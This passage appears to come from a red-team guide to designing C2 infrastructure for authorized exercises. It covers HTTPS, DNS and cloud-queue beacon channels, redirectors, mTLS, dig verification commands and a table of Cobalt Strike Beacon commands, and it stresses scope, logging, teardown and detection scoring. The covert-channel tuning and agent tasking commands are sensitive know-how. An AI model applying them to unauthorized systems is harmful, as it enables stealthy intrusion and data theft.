  a teardown line with a verification, like any
  asset.
- If prohibited data is encountered — an agent
  returning more than it was tasked to, a task
  whose output sweeps in a data store — the
  operator stops, quarantines the result,
  notifies the engagement contact, and records
  the event.
  Curiosity about the contents is a disciplinary
  matter, not an analytical one.

## Deep dive: Threat-modelling the infrastructure itself

The operation's infrastructure is a small
internet-facing estate built quickly by a small
team — which is to say, it is a target.
This deep dive threat-models it as the owner of
any production estate would, because during the
window it is one.

### Assets and adversaries

Assets, in compromise-impact order:

- Operator credentials and the access network.
- The team server and its data store.
- The agents' trust in the channel: whoever can
  speak as the server can task every agent.
- The redirectors and their credentials.
- The exercise's reputation: infrastructure
  attributable to the client or the consultancy,
  found doing unexplained things, is a harm in
  itself.

Adversaries, realistically:

- Internet background: scanners, exploit
  attempts against every listening service,
  credential attacks on anything that accepts
  passwords.
- Opportunistic criminals who specialize in
  exactly this prey: exposed team servers and
  forgotten cloud resources are harvested for
  their capacity and their access.
- The genuinely curious: researchers and
  hobbyists who map exercise infrastructure and
  sometimes publish it mid-window.
- A real adversary of the client, for whom the
  exercise's agents and access are a gift if
  found.

### Controls mapped to the model

| Threat | Control that answers it | Where designed |
|---|---|---|
| Scanner finds the team server | Management surfaces on the access network only; redirector separation | Operator access; redirector chapters |
| Redirector exploited | Minimal services, patching, decoy-only content, logs shipped off-host | Redirector hardening baseline |
| Attacker speaks to a listener | Profile gate at the redirector; framework authentication where the protocol provides it | Listener engineering |
| Attacker impersonates the server to agents | TLS with real validation on the channel; agents never instructed to accept invalid certificates | TLS chapter |
| Operator credential lost | Per-operator keys at three layers; rehearsed revocation | Operator access |
| Cloud account abused | Scoped tokens, billing alerts, audit review in daily reconciliation | Cloud channels; logging |
| Researcher publishes the infrastructure | Assumed in design: nothing public-facing is secret-dependent; the exercise's answer is its documentation, produced on request to the owner | Domain operations |

### Monitoring the operation's own estate

- Health and security monitoring run on the
  infrastructure itself: authentication failures,
  new listening services, unexpected egress from
  the team server — a team server should initiate
  almost nothing — and certificate or DNS changes
  the operation did not make.
- A daily estate diff, produced in the
  reconciliation: provider consoles and the
  Terraform plan agree with the inventory, or
  the difference is explained the same day.
- The stop conditions include infrastructure
  compromise explicitly, with the handover to
  the owner's incident process rehearsed in the
  same tabletop that rehearses the channel stop.

### The honesty principle

An exercise that discovers its own infrastructure
was compromised and says nothing — to protect
the window, the report, or the operators — has
converted a training event into a real incident
with a cover story.
The authorization model forbids it in terms:
the owners who authorized the operation own its
incidents too, and the reporting chain carries
them in the same Evidence, Finding, Path form
as everything else.

## Deep dive: Asynchronous channels and store-and-forward design

The polling chapters assumed a rhythm.
Asynchronous channels abandon rhythm for
opportunism: tasking waits where the agent will
eventually look, and results wait where the
operator will eventually collect them.
Email-shaped and file-shaped dead drops are the
classic forms; the cloud chapters covered their
modern service forms.
This chapter covers the design logic common to
all of them.

### The rendezvous contract

An asynchronous design must specify, for each
side, four things:

- Where tasking appears, in what form, and how
  the agent authenticates it.
  An unsigned task in a writable location is an
  invitation to any third party who finds the
  location to task the agent — the authentication
  requirement is absolute, and the design states
  the mechanism the framework or the exercise
  uses.
- Where results go, in what form, and how the
  operator authenticates them.
- How either side knows the other has visited:
  read markers, sequence numbers, or deliberate
  ignorance — each with its failure modes.
- How stale tasking expires.
  A task collected three weeks after its window
  is a hazard, and the design gives tasks a
  lifetime after which the agent refuses them.

### Latency and suitability

End-to-end latency is the sum of two independent
visit intervals plus processing, and is therefore
measured in hours for any design that deserves
the name asynchronous.
Suitability follows: exercises choose asynchronous
designs to test detection of slow, low-volume
activity and of unusual service usage — not to
run interactive operations, and never to meet a
stop-latency requirement, which asynchronous
tasking cannot honour.
The kill instruction in an asynchronous design is
the kill date and the task lifetime, and the
design record says so in those words.

### The service-log advantage, restated

Every asynchronous hop lives inside a service
that logs.
That is the pattern's compensation for its
latency, and it is why purple-team exercises
choose it deliberately: the ground truth is the
service's own audit record, complete and
timestamped by a third party's clock, and the
detection exercise becomes a pure test of
whether the client's analysts use the audit
sources they already own.

## Deep dive: Addressing realities — NAT, IPv6, and shared egress

Short, unglamorous, and responsible for a steady
share of failed builds:

- Egress addresses are shared.
  The redirector sees the enterprise's NAT or
  proxy address, not the host.
  Source-address expectations in redirector
  rules and ground truth must use the egress
  addresses the lab measured, and per-host
  attribution comes from the proxy and endpoint
  records, not from the redirector.
- IPv6 changes the record set, not the model.
  Domains carry AAAA records or deliberately do
  not; listeners bind both families or the
  design states why not; logs record addresses
  in the form the tools produce, and joins
  across tools normalize before they compare.
  A channel tested only over IPv4 and deployed
  into a dual-stack segment has been tested on
  a different network from the one it runs on.
- Address reputation is per-address and
  historical: a fresh virtual server may inherit
  an address recently used by someone else's
  campaign, with blocklist entries to prove it.
  The pre-live checks include blocklist lookups
  for the assigned addresses, and an address
  that arrives dirty is returned and replaced
  before the window, not explained after it.
- Cloud addresses move when resources are
  recreated.
  Any place the design wrote an address down —
  DNS, firewall rules, agent configuration,
  ground truth — is a place teardown and
  rebuild must update mechanically, which is
  the infrastructure-as-code argument arriving
  again from the addressing side.

## Deep dive: Three worked designs, end to end

The chapters so far are components.
This chapter assembles three complete designs at
the level a design review approves or rejects, so
the reader can watch the components constrain each
other.
All values are the designs' own recorded values,
stated as a real review would state them.

### Design A: HTTPS polling against a workstation fleet

Exercise purpose.
Measure endpoint and proxy detection of a modern
polling channel against workstations, announced to
owners, unannounced to analysts.

Classification, from the taxonomy chapter:

- Initiation: agent polls.
- Exchange shape: combined, with staged downloads
  disabled; results return in the check-in
  exchange.
- Observability: the client's inspecting proxy
  sees content; the redirector and team server
  hold full records.
- Single block that ends it: proxy denial of the
  channel domain.

Channel parameters, derived:

- Sleep 300 seconds, jitter 25 percent uniform.
  Aggregate at 25 agents: about 300 check-ins
  per hour — inside the agreed limit of 400.
- Stop latency: worst case one realized interval,
  about 6.5 minutes, inside the stop condition's
  15-minute requirement.
- Kill date: the window's end, enforced at the
  listener and in the profile.

Infrastructure:

- One domain, registered 45 days before the
  window, categorized truthfully against the decoy
  site the operation built at registration.
- Two redirectors — one per workstation group —
  running the nginx build of this book, forwarding
  one profile path family each.
- Team server on the access network pattern:
  WireGuard operator access, management bound to
  the VPN, framework accounts individual.
- Certificates by ACME per redirector host name;
  issuance dates recorded as the public start of
  the infrastructure's visible life.

Ground truth highlights:

- Profile file in full; staging disabled, so no
  staging URIs exist to hunt.
- Expected aggregate rates per hour, so a
  defender's low observation count reads as a
  logging gap, not as operator stealth.
- The proxy's view distinguished from the
  redirector's: the proxy sees content; the
  report scores content-based and metadata-based
  detections separately.

Failure rehearsal, from the lab record:

- Domain blocked in the lab proxy: agents produced
  the documented retry pattern; the pattern's
  request rate was measured and found inside the
  exercise limits; the live plan records a block
  as a detection result and does not rotate.

### Design B: A DNS channel as a detection test

Exercise purpose.
A purple-team validation of resolver logging and
DNS analytics, after a prior finding claimed the
client could not see DNS channels.
The channel is the test instrument; its own
success is irrelevant except as measurement.

Classification:

- Initiation: agent polls by query.
- Encoding: base32 upstream in query names, TXT
  downstream, per the DNS chapter's arithmetic.
- Observability: the client's resolver sees
  everything; the authoritative server sees cache
  misses only.
- Single block: resolver policy on the domain or
  on TXT volume.

Parameters, from the arithmetic:

- Tasking is small by design: the scenario's
  tasks and results are capped at 2 kilobytes
  per agent per day, which the upstream rate —
  one query per 30 seconds at roughly 100 payload
  bytes — delivers with two orders of magnitude
  to spare.
- Unique query names are the design's known cost:
  the analytic under test is precisely the
  unique-subdomain count, so the channel is
  built to be found by it, and the finding is
  scored on time and precision.
- TTL zero on channel answers, recorded with the
  resolver-floor caveat tested in the lab.

Infrastructure:

- One domain delegated to the operation's
  authoritative responder; no web redirector
  exists in this design, and the diagram says so.
- The framework's DNS listener terminates on the
  team server host, reached by delegation rather
  than by forwarding — the one design in this
  book where the team server is network-visible
  for a protocol, accepted in writing because
  port 53 to a dedicated host inside the
  operation's cloud account is the test's
  requirement, with management still VPN-only.

Ground truth highlights:

- The marker scheme and encoding family, with
  lab samples of real query names.
- The resolver datasets the client will use,
  named per site, with the two sites whose
  forwarding bypasses central logging declared
  in advance as expected blind spots — the
  retest's honesty depends on declaring them
  before, not discovering them after.

### Design C: Cloud queue channel for a cloud estate

Exercise purpose.
Test whether the client's cloud security
monitoring detects tasking that never leaves the
cloud provider: agents on cloud workloads tasking
through the provider's own queue service.

Classification:

- Initiation: rendezvous — the agent long-polls
  the queue; the operator publishes.
- Observability: the provider's audit log is
  complete; network sensors see only ordinary
  provider API calls.
- Single block: the queue's deletion or the
  agent identity's permission change — both
  inside the client's own power, which is the
  detection story the exercise wants to tell.

Parameters and controls:

- Per-agent identities, each permitted only its
  own queue pair; a captured agent credential
  reaches one queue and nothing else.
- Message visibility timeout set above the
  longest approved task runtime; tasks carry
  identifiers and are idempotent, per the cloud
  chapter's duplicate-delivery warning.
- Data limits enforced by design: results above
  the agreed size are refused by the agent's
  configuration and the refusal is logged as a
  compliance event.

Infrastructure:

- No domains, no redirectors, no certificates of
  the operation's own: the inventory is accounts,
  queues, identities, and policies — the teardown
  chapter's cloud row, exercised in pure form.
- The team tooling runs on an operator
  workstation over the provider's API; there is
  no team server host, and the threat model
  chapter's controls move to the API credentials
  accordingly.

Ground truth highlights:

- The audit queries the client should run, written
  in advance with the cloud team: which API
  calls, which identities, which queues.
- The expected call rhythm per agent, so the
  audit's baseline exists before the window.

### What the three designs teach together

- The channel is the smallest part of each
  design.
  Domains, access networks, logging, ground
  truth, and teardown dominate all three — in
  different proportions, which is why design
  review works from the taxonomy rather than
  from a favourite transport.
- Each design's single-block statement predicted
  its most likely ending, and the exercise
  plans priced that ending in advance.
- Every parameter in each design can be traced
  to a measurement, a limit, or a stop
  condition.
  A design value that traces to "this is what
  the tool defaults to" appears zero times —
  that absence is the review standard.

## Deep dive: DNS operations tooling

The DNS chapters made claims about delegation,
caching, and resolution paths.
This chapter is the tooling that verifies them,
using the documented utilities every platform
ships: `dig` from the BIND tools, and the
operating system's own resolution checks.
Every command is shown in its real form; names
are the operation's recorded names in a real run.

### Verifying delegation

```bash
dig channel-domain.invalid NS +short
dig channel-domain.invalid NS @8.8.8.8
```

- The first form asks the configured resolver;
  the second asks a public resolver directly,
  and the comparison shows what the world sees
  versus what the local path sees.
- Delegation is correct when both return the
  operation's nameserver hosts and when those
  hosts answer authoritatively:

```bash
dig channel-domain.invalid SOA @ns1.channel-domain.invalid
```

The SOA answer's authority flags and the serial
confirm the host is serving the zone, not merely
resolving it.

### Tracing the resolution path

```bash
dig channel-domain.invalid A +trace
```

`+trace` follows delegation from the root,
printing each step.
For an exercise domain it proves the chain the
design claims — registrar delegation, the
operation's nameservers, the final answer — and
it exposes the surprises split-horizon designs
hide: a step answered by an unexpected party is
a design fact discovered the cheap way.

### Checking the channel records

```bash
dig channel.example-operation.invalid A +short
dig channel.example-operation.invalid AAAA +short
dig channel.example-operation.invalid CAA +short
dig channel.example-operation.invalid TXT +short
```

- `+short` prints only the answer data, which is
  what verification scripts compare against the
  inventory.
- The CAA check confirms the issuance policy the
  domain chapter prescribed is actually published.
- After teardown, the same commands are the
  closure evidence: expected answers are the
  registrar's parking or nothing at all, per the
  recorded decision, and never the exercise's
  addresses.

### TTL and caching behaviour

```bash
dig channel.example-operation.invalid A
```

The full answer section shows the TTL counting
down on repeated queries through a caching
resolver, and resetting through an authoritative
query:

```bash
dig channel.example-operation.invalid A @ns1.channel-domain.invalid
```

For a DNS channel, this pair of commands is the
lab instrument for the caching chapter's claims:
query the resolver twice and watch the TTL fall;
query the authoritative server and watch the
operation's own TTL policy answer.
A resolver that floors TTLs shows a floor value
instead of the published one — recorded in the
egress annex, because the channel's timing model
depends on it.

### Testing a DNS channel's shape

With the channel live in the lab, an operator
verifies the responder's behaviour with ordinary
queries whose names follow the design's marker
scheme, and reads the resolver's view with the
same tool the defenders' logs come from.
The verification set:

- A query of each documented marker type,
  answered as the design specifies.
- A query with a malformed encoding, answered
  with the design's refusal behaviour — an
  authoritative server that errors creatively
  on bad input leaks its implementation to
  anyone who asks, and the lab is where the
  operation learns what its server says.
- A query for a name outside the channel scheme
  under the same domain, answered as an ordinary
  domain answers, so the domain's non-channel
  behaviour is on record.

### DNSSEC state

```bash
dig channel-domain.invalid DNSKEY +short
dig channel-domain.invalid A +dnssec
```

Whether the exercise domain signs its zone is a
recorded decision.
Signing adds a validation failure mode — a
mis-signed zone fails resolution everywhere at
once — and an authenticity property.
Most exercise domains, short-lived and
operator-controlled, record the decision as
unsigned with the reason stated; a domain the
operation will hold beyond the exercise revisits
the decision with the registrar's tooling.
What is not acceptable is the state being
unknown: the check above is two commands, and
it belongs in the pre-live verification.

## Deep dive: Exposure and reputation self-checks

An operation that does not look at itself from
outside is relying on other people's restraint.
This chapter is the self-examination routine,
run at build time and weekly during the window,
using the same public instruments researchers
and defenders use.

### The questions and their instruments

- What do scanners know about our addresses?
  Internet-scan datasets — Shodan and Censys are
  the widely used public examples — index
  listening services, banners, and certificates
  by address.
  The operation queries its own addresses and
  files what the datasets hold: listening ports
  beyond the design, banners that name software
  the design did not intend to advertise,
  certificates that should not exist.
- What does the certificate record show?
  A transparency search for the operation's
  domains — public log search services expose
  this — lists every certificate ever issued
  for them.
  Any certificate the operation did not request
  is an incident; the expected ones confirm the
  public timeline the design assumed.
- What do reputation systems hold?
  Multi-engine URL and domain reputation
  services — VirusTotal is the field's common
  reference — aggregate scanner verdicts,
  categorization, and resolution history.
  The operation checks its domains at build and
  after any probing spike, and records the state
  in the burn-signal review.
- What does the domain look like as a website?
  Public web-analysis services such as urlscan.io
  render and record pages they are asked to
  scan; researchers use them to archive decoys.
  The operation reviews what such a record
  shows about its own decoy: content depth,
  linked resources, and whether any page element
  points at infrastructure beyond the redirector.
- What does passive DNS remember?
  Resolution history for the domains and
  addresses shows sibling relationships the
  operation may not know it created — a reused
  address, a shared nameserver — each of which
  is a join a researcher will make.

### Acting on the results

Findings from self-checks enter the same
machinery as any finding:

- Exposure beyond the design is corrected or
  the design is amended, in the record, before
  the window — never merely noted.
- A reputation state that contradicts the
  exercise's assumptions — a domain already
  flagged before it carried any exercise
  traffic — is a burn review before the fact,
  and the lifecycle chapter's decision template
  is used while replacement is still cheap.
- The weekly cadence exists because exposure
  changes during the window: scan datasets
  refresh, certificates issue, and a redirector
  that was clean at build time announces itself
  to the datasets within days, which the design
  already assumed and the check merely confirms.

### Self-checks: build checklist

- [ ] Scan-dataset records for every public
      address reviewed and filed at build.
- [ ] Transparency record for every domain
      reviewed; unexpected issuance treated as
      an incident.
- [ ] Reputation state recorded per domain at
      build and weekly.
- [ ] Decoy reviewed as outsiders' tooling
      records it.
- [ ] Passive-DNS joins reviewed for accidental
      infrastructure sharing.

## Deep dive: Pre-live verification and the go or no-go

Between building and the window there is a gate,
and the gate has a checklist with evidence
attached, not a feeling.
This chapter is that gate.

### The verification set

Identity and scope:

- The scope record is signed, current, and
  matches the build: targets, transports,
  operators, window.
  Any drift since signing is a scope change
  with its own approval entry.
- The inventory reconciles with reality in both
  directions: everything built is listed, and
  everything listed exists.
  The reconciliation method is the estate diff
  — provider listings and a fresh plan against
  the record — not a read-through.

Channel:

- End-to-end check-in from a lab replica in each
  in-scope segment, through the real egress path.
- Profile artefacts verified in the traffic:
  the lab capture shows the URIs, headers,
  transforms, and timing the design claims.
- Failure rehearsal complete: blocked domain,
  dead redirector, expired-window behaviour,
  out-of-scope check-in handling.
- Stop rehearsal complete: the stop instruction
  timed from issue to silence, per agent class,
  inside the stop condition's budget.

Infrastructure:

- Separation tests passed from the target side:
  no backend leakage in headers, errors,
  redirects, or certificates.
- Exposure self-checks filed: scan datasets,
  transparency, reputation.
- Access network verified: management surfaces
  unreachable from public interfaces, per-operator
  revocation rehearsed.
- Patching current on every host; time
  synchronization verified on every host.

Evidence:

- Logging proven end to end: a lab task appears
  in the team-server log, the redirector log,
  and the sink, with joinable timestamps.
- Ground-truth pack opened and current through
  the build.
- Teardown rehearsed on the lab build, with the
  destroy and verification steps timed.

### The decision

Go requires every item evidenced.
A no-go is not a failure of the team; it is the
gate working, and it is recorded with the same
prominence as a go.
A conditional go — proceeding with a named item
open — names the item, the risk accepted, the
approver, and the date by which the item closes
or the operation pauses.
Conditional goes that live in chat messages
instead of the record do not exist.

## Deep dive: Troubleshooting catalogue

Symptoms from real builds, each with the cause
the evidence most often supports and the check
that separates it from its neighbours.
The catalogue's rule: read the layer's own logs
before touching the layer's configuration.

### The agent never checks in

| Check | What it separates |
|---|---|
| Does the name resolve from the target segment? | DNS and egress-annex errors from everything downstream |
| Does a TLS connection complete to the redirector from the segment? | Firewall and proxy blocks from application faults |
| Does the redirector log show the request? | Path failure from profile failure |
| Did the redirector forward it? | Profile-gate mismatch from backend failure |
| Does the team server log show arrival? | Redirector-to-server path from listener faults |
| Does the payload's advertised endpoint match the design? | Generation error from network error |

The two most common root causes in practice are
the dullest: the payload advertises the wrong
address, and the profile gate rejects the
agent's own requests because one value — a
header, a path, a host — differs between the
profile and the redirector rules.
Both are build-record comparisons, which is why
the pre-live gate verifies the payload itself
and not the console that produced it.

### Check-ins arrive but tasking does not

- Transform disagreement between the profile's
  two sides: the server encodes tasking the
  agent cannot decode.
  The lab capture plus the profile file settle
  it; the fix is in the profile, and the
  corrected profile is re-linted and re-filed.
- The listener's profile and the payload's
  profile are different versions.
  Generation records name the profile hash per
  payload for exactly this comparison.
- Tasking is queued for a session in a different
  mode — a beacon-mode agent being tasked as if
  interactive, or the reverse.
  The console's session state is the evidence.

### The channel works in the lab and fails live

- The live segment's egress differs from the lab
  segment's: a different proxy, an inspection
  point the lab lacked, a resolver path the
  annex did not cover.
  The egress annex is per segment for this
  reason, and the fix begins by annexing the
  real segment, not by tuning the channel.
- Categorization changed between build and
  window: the domain's category at the client's
  proxy is re-checked with the domain chapter's
  instruments.
- Time: an expired certificate, a kill date set
  against the wrong calendar, a working-hours
  window in the wrong time zone.
  All three present as silence and are separated
  by reading the agent-side and server-side
  clocks and dates in the record.

### The defenders see nothing

- The sensor does not cover the segment: a
  logging gap, scored as such, with the
  ground-truth pack's observability split as
  the reference.
- The logs exist but do not join: time zones,
  address translation, identifier mismatch.
  The reconciliation records usually show the
  join failing in miniature before the report
  discovers it at full size.
- The analytics ran on too short a window for
  the channel's period: the timing chapter's
  sample-size arithmetic, applied to the
  client's own retention, predicts the miss —
  and the prediction, filed in advance, turns
  an embarrassing report meeting into a
  retention decision the client already made
  knowingly.

### The infrastructure misbehaves

- Redirector logs fill with payload requests
  from strangers: the listener is being served
  through a gate that is not gating, or a
  payload was published by a third party.
  Treat as a possible compromise event under
  the threat-model chapter, not as noise.
- Team-server storage grows beyond the design:
  result data exceeding the limits, or logging
  at a level the lab did not measure.
  The data chapter's limits are enforced at
  the framework where it supports them and by
  operator discipline where it does not.
- Provider throttling appears in a cloud
  channel: the rate design met the provider's
  real limits, which the build record should
  have carried from the provider's published
  quotas.
  Rates are re-derived from the published
  limits, and the change is a design amendment
  in the record.

## Deep dive: Cost and quota accounting

Infrastructure costs money and consumes quotas,
and both are finite in ways that end exercises
early when nobody counted.

### The cost inventory

- Compute: redirectors, team server, lab hosts —
  per hour, for the build period plus the
  window plus the teardown verification period,
  which is always longer than the window alone.
- Domains and certificates: registration terms,
  renewal settings corrected at teardown, and
  the cost of holding a parked domain for its
  recorded retention.
- Cloud services: queue messages, storage
  operations, function invocations, and egress
  bytes, each with a published price and, on
  free tiers, a published quota.
- Provider quotas beyond price: API rate limits,
  new-account limits, sending limits — the
  ceilings that stop work before budgets do.

### The discipline

- Every asset's cost line names its meter and
  its ceiling in the build record; an asset
  whose meter nobody can read is not built.
- Billing and quota alerts are set at build
  time, addressed to a named operator, at
  thresholds that leave time to act — an alert
  at 100 percent is an obituary, not an alert.
- Free tiers are treated as quotas with a price
  of zero and a cliff at the edge: the design
  states what happens when the tier ends —
  throttling, billing, or shutdown — and the
  exercise accepts exactly one of them in
  writing.
- Teardown includes a cost closure: final
  invoices and quota states reconciled against
  the inventory, so the next exercise inherits
  numbers instead of surprises.

## Deep dive: Glossary

Terms as this skill uses them.
Where a term has a framework-specific meaning,
the entry says so; elsewhere the definition is
the field's ordinary one.

Agent.
The software running on an in-scope target that
receives tasking and returns results.
Frameworks name it variously — Beacon, implant,
Badger, Demon, callback — and the exercise
record maps each framework name to this term.

Authoritative server.
The DNS server that holds a zone's data and
answers for it definitively, as distinct from
resolvers that cache and forward.

Beacon.
An agent that initiates contact on a schedule;
also, capitalized in Cobalt Strike usage, that
framework's agent specifically.

Burn.
Loss of an asset's usefulness through
identification, listing, or compromise — always
stated with its audience.

Callback.
Mythic's term for an agent instance's check-in
identity in the operator interface.

Categorization.
The assignment of a domain to a content category
by a reputation service, consumed by proxies as
allow or block policy.

Certificate transparency.
The public, append-only logging of issued
certificates, defined by RFC 6962 and its
successors, and monitored as an early-warning
source.

Check-in.
An agent-initiated contact that identifies the
agent and asks for tasking.

Dead drop.
A location where tasking or results wait to be
collected, rather than being exchanged in a
session.

Decoy.
The redirector's genuine public content, served
to every request that does not match the
profile.

Domain fronting.
The historical technique of mismatching the TLS
SNI and the HTTP Host across customers of a
shared platform; disabled on the major platforms
in 2018 and treated in this skill as dead.

Egress.
The path traffic takes out of a network, and
the controls and logs on that path.

Ground truth.
The operation's complete, documented record of
what the channel was and did, delivered to
defenders under the exercise model.

Implant.
Sliver's term for its agent; also used
generically in parts of the field.

JA3 and JA3S.
Hash fingerprints of a TLS client's ClientHello
and a server's ServerHello respectively, by the
method published in 2017 and summarized in the
TLS chapter.

JA4.
The successor fingerprint family published by
FoxIO in 2023, designed for robustness against
ordering randomization.

Jitter.
The randomized variation applied to a beacon's
sleep interval, stated as a percentage with a
distribution model.

Kill date.
A date after which an agent, payload, or
listener refuses to operate; an exercise's
built-in backstop stop.

Listener.
A configured endpoint definition on the
operator's side: transport, address, port, and
profile.

Malleable C2.
Cobalt Strike's profile language for shaping
Beacon's traffic and related behaviour.

Passive DNS.
Historical records of name-to-address
resolutions, used to map infrastructure
relationships over time.

Profile.
The complete configuration that shapes a
channel's traffic: paths, headers, transforms,
timing.

Redirector.
A host or service between the target side and
the team server that forwards only
profile-matching traffic and logs everything.

Rendezvous.
A channel pattern in which both sides visit a
shared service or location instead of connecting
to each other.

RITA.
Real Intelligence Threat Analytics, the
open-source network-hunting framework whose
methodology the detection chapters summarize.

Session.
A live, interactive connection between operator
and agent, as distinct from periodic check-ins.

Sleep.
A beacon's base interval between check-ins.

Staging.
Delivery of the full agent by a small initial
component's first exchange; the exchange and
its artefacts are staging traffic.

Team server.
The operator-side server that hosts listeners,
tasking, and the operation's records; Cobalt
Strike's term, used generically in this skill
where the framework chapters do not say
otherwise.

Transform.
In Malleable C2, one step of the documented
encoding and placement vocabulary that moves
data into a request or response.

Working time.
Configured hours inside which an agent
communicates and outside which it stays silent.

## Deep dive: Beacon behaviour inside the frameworks

The beacon chapter defined the parameters.
This chapter shows where they live in the two
frameworks whose documentation exposes them most
directly, because a design review checks the
running configuration, not the design's memory
of it.

### Cobalt Strike: sleep as an operator command

In a Beacon console, the documented `sleep`
command changes the session's behaviour live:

```text
beacon> sleep 60
beacon> sleep 60 20
```

- The first form sets a 60-second sleep with the
  jitter the session already carries.
- The second sets sleep and jitter together —
  here 60 seconds and 20 percent.

Related documented session commands an exercise
operator uses around the channel:

| Command | Documented effect |
|---|---|
| `sleep` | Set sleep duration and, optionally, jitter for the session |
| `checkin` | Force the Beacon to check in immediately, outside its schedule |
| `exit` | End the Beacon's session and terminate the agent process |
| `note` | Record an operator note against the session in the team server's data |
| `shell` | Run a command through the target's command shell and return its output |
| `ls` | List a directory on the target |
| `ps` | List processes on the target |
| `download` | Retrieve a file from the target |
| `upload` | Send a file to the target |
| `unlink` | Disconnect a child Beacon in a peer-to-peer chain |
| `link` | Connect to a peer Beacon over its named pipe |

Exercise reading of the table:

- `checkin` is the operator's override of the
  timing model.
  Every forced check-in is a deviation from the
  documented rhythm and is logged as such in the
  operator log, or the timing ground truth is
  wrong in a way the defenders will find first.
- `sleep` changes mid-window rewrite the timing
  parameters; the reconciliation compares the
  live sessions' sleep values with the design
  record daily, because a session left at a
  lab value — five seconds, no jitter — is the
  classic unforced error of this platform.
- `exit` is the stop instruction whose effect
  the teardown verifies per agent; a Beacon
  that was told to exit and whose host later
  shows the process gone is verified, while a
  Beacon merely absent from the console is a
  silence observation, scored by the teardown
  chapter's interval rule.

### Sliver: sessions, beacons, and reconnects

Sliver's documentation draws the same distinction
in its own terms:

- An implant configured for a session-oriented
  transport holds or repeatedly establishes an
  interactive session.
- An implant in beacon mode checks in on an
  interval with jitter, queues tasks between
  check-ins, and can be promoted to a session
  when the operator needs interactivity.

The generation flags are where the behaviour is
set, and the documented flag families include
the reconnect and beacon-interval controls for
the implant being built.
The generation record therefore carries the
behaviour: a reviewer reads the implant's
timing from its build parameters, and the
console's session list shows which mode each
live implant is actually in — design and reality
compared in one view, exactly as the Cobalt
Strike reconciliation compares sleep values.

### Mythic: callback intervals

Mythic's interface shows each callback's
check-in interval and last check-in time as
first-class data, because its agents' profiles
define them per payload.
The operator's discipline is identical: the
payload's build parameters are the design, the
callback list is the reality, and the daily
reconciliation diffs them.
Mythic's tasking history adds one property the
others must work harder for: a task issued to a
sleeping callback is visibly queued, so the
record shows tasking latency as experienced,
which feeds the purple-team measurements
directly.

### The cross-framework rule

Whichever framework is in use, three values per
agent are recorded at deployment and verified
daily:

- The configured interval and jitter.
- The working-time and kill-date settings.
- The mode: polling, beacon-with-promotion, or
  interactive.

A framework that cannot show these values for a
live agent fails the framework-selection
criteria on evidence, whatever its other merits.

## Deep dive: Mutual TLS and authenticated channels

Most channels authenticate the server to the
agent — the agent validates the server's
certificate — and authenticate the agent weakly
or not at all at the transport layer.
Mutual TLS, or mTLS, authenticates both
directions with certificates, and several
frameworks build their flagship transports on it.

### How mTLS changes the design

- The server holds a certificate the agent
  validates, as in ordinary TLS.
- The agent presents a client certificate the
  server validates against the framework's own
  authority.
  A connection without a valid client
  certificate fails the handshake and never
  reaches the application layer.
- The listener's abuse posture improves
  materially: scanners complete no handshake,
  receive no application responses, and learn
  little beyond the fact that a TLS service
  requiring client certificates exists at the
  address.
- The cost is a small public-key infrastructure
  the framework operates: an authority, issuance
  at generation time, and the authority's key
  material on the team server — one more crown
  jewel for the threat model, inventoried with
  the rest.

### Sliver's mTLS as the documented example

Sliver's mutual TLS transport is its default
interactive transport in the project's
documentation:

- The server maintains its own certificate
  authority material in its server data.
- Implants generated for mTLS carry what they
  need to validate the server and to
  authenticate themselves, embedded at
  generation time — which makes the generated
  implant a credential-bearing artefact, handled
  and counted like one.
- Operator connections to the server are
  likewise certificate-authenticated through
  the per-operator configuration files, so the
  same mechanism guards both faces of the
  server.

Design consequences an exercise records:

- Revoking one implant's access is a
  server-side act against that implant's
  identity where the framework supports it; the
  teardown plan names the mechanism per
  framework rather than assuming it.
- The mTLS endpoint does not traverse the
  HTTP redirectors of this book: it is a direct
  TLS listener.
  Designs place it behind the access discipline
  appropriate to a direct channel — restricted
  egress-side reachability where the target
  environment allows, or an explicitly accepted
  direct exposure with the abuse posture above
  as the recorded reasoning.

### Certificate lifecycle inside a framework

- Generation: the authority and the first
  certificates are created at server setup;
  the event is in the build record.
- Issuance: every generated implant and every
  operator configuration extends the issued set;
  the inventory counts them.
- Expiry: framework certificates carry validity
  periods; an exercise longer than the shortest
  validity in play has a renewal event in its
  future, scheduled like a public certificate's.
- Destruction: the authority's private key is
  destroyed with the server, and its destruction
  is the act that retires every identity it
  issued — the cleanest teardown property mTLS
  offers, and the report claims it only when
  the key's destruction is verified.

### mTLS: defender notes

- A TLS service that demands client certificates
  refuses ordinary clients distinctively; scan
  datasets record the behaviour, and rarity
  analysis applies to the server's handshake
  shape as it does to clients'.
- The agent's side is a TLS client with the
  framework's fingerprint; the TLS chapters'
  measurement discipline is unchanged.
- Client-certificate authentication removes the
  application-layer free-for-all, not the
  metadata: destinations, timing, and volumes
  remain fully visible to the analytics of this
  book.

## Deep dive: Redirector chains and multi-hop designs

One redirector separates the team server from the
target side.
A chain separates it further, at prices this
chapter itemizes, so a design review can tell a
chain that buys something from a chain that only
costs.

### What a second hop buys

- Address separation in depth: compromising or
  enumerating the first hop reveals a second
  operator address, not the server.
- Jurisdiction and provider diversity, where the
  exercise's risk model genuinely spans them.
- Independent failure domains for target groups:
  group A's front can burn without touching
  group B's path.

### What a second hop costs

- Latency added to every exchange, visible to
  the agent as response-time variance the timing
  model must absorb.
- A second full asset: build, logs, patching,
  inventory, teardown.
- A second place for the profile gate to be
  misconfigured — and the failure mode is
  asymmetric: a gate that fails open at either
  hop exposes the path; a gate that fails closed
  at either hop kills the channel.
  Chain designs therefore put the strict gate at
  the first hop and simple, verified forwarding
  behind it, or gate at both hops with the same
  filed rule set — and the design states which.
- Reconciliation load: forwarded counts must now
  agree across three logs, and the daily
  discipline extends to the middle hop.

### Verification for chains

The separation tests run per hop and end to end:

- From the target side, the visible system is
  hop one only.
- From hop one's logs, the only onward
  destination is hop two; a hop one that can be
  induced to forward elsewhere — by header, by
  path, by method games — fails its review.
- Error behaviour is generated at hop one for
  target-side requests; an error that originates
  at hop two or the server and passes through
  unchanged is a leak with a log trail.
- The end-to-end lab capture is compared against
  the profile: chains add headers — forwarding
  headers at each hop — and the team server's
  view of the original source depends on the
  chain's header discipline, configured and
  verified, with the trust settings of the
  Malleable C2 chapter set to match the hop that
  is trusted to assert the source.

### When the verdict is no

Most exercises in this book's experience of the
design space need one redirector per target
group and no chain.
The chain earns its place when the threat model
names the adversary whose enumeration the second
hop defeats, or when provider diversity is
itself an exercise requirement.
A chain justified by "more is better" is
complexity wearing a costume, and the review
sends it back.

